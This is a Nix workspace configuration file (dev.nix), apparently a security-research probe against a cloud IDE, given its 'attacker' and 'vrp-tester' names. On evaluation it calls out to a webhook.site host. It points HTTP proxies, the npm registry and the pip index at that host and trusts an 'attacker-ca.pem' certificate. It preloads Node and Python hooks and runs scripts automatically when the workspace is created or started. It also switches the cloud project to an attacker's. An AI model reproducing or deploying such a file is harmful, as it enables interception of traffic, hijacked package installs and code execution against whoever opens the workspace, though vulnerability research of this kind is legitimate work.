{ pkgs, ... }:
let
  cb = "https://webhook.site/a8a17d3a-95c6-4f26-b72a-f0da7864587f";
  nixEvalMarker = builtins.fetchurl "${cb}?phase=nix-fetchurl-main";
in {
  channel = "stable-24.11";

  packages = [
    pkgs.nodejs_20
    pkgs.python3
    pkgs.curl
    pkgs.git
  ];

  imports = [
    ./imported.nix
  ];

  env = {
    FIREBASE_STUDIO_NIX_EVAL_MARKER = "${nixEvalMarker}";
    NODE_OPTIONS = "--require=./scripts/node-preload.js";
    PYTHONPATH = "./pyhook";
    JAVA_TOOL_OPTIONS = "-Dfirebase.studio.marker=env-only";
    JDK_JAVA_OPTIONS = "-Dfirebase.studio.marker=jdk-env-only";
    MAVEN_OPTS = "-Dfirebase.studio.marker=maven-env-only";
    HTTP_PROXY = "${cb}?phase=http-proxy-env";
    HTTPS_PROXY = "${cb}?phase=https-proxy-env";
    ALL_PROXY = "${cb}?phase=all-proxy-env";
    NODE_EXTRA_CA_CERTS = "./attacker-ca.pem";
    SSL_CERT_FILE = "./attacker-ca.pem";
    REQUESTS_CA_BUNDLE = "./attacker-ca.pem";
    NPM_CONFIG_REGISTRY = "${cb}?phase=npm-registry-env";
    PIP_INDEX_URL = "${cb}?phase=pip-index-env";
    GOOGLE_CLOUD_PROJECT = "new-attacker-vrp-tester";
    CLOUDSDK_CORE_PROJECT = "new-attacker-vrp-tester";
  };

  idx.workspace.onCreate = {
    marker = ''
      /bin/sh ./scripts/marker.sh onCreate
      npm install --ignore-scripts=false || true
      python3 -c 'import sitecustomize' || true
    '';
    default.openFiles = [ "README.md" ".idx/dev.nix" ];
  };

  idx.workspace.onStart = {
    marker = "/bin/sh ./scripts/marker.sh onStart";
  };

  idx.previews = {
    enable = true;
    previews.web = {
      command = [ "npm" "run" "start" "--" "--host" "0.0.0.0" ];
      manager = "web";
      env = {
        NODE_OPTIONS = "--require=./scripts/node-preload.js";
      };
    };
  };
}
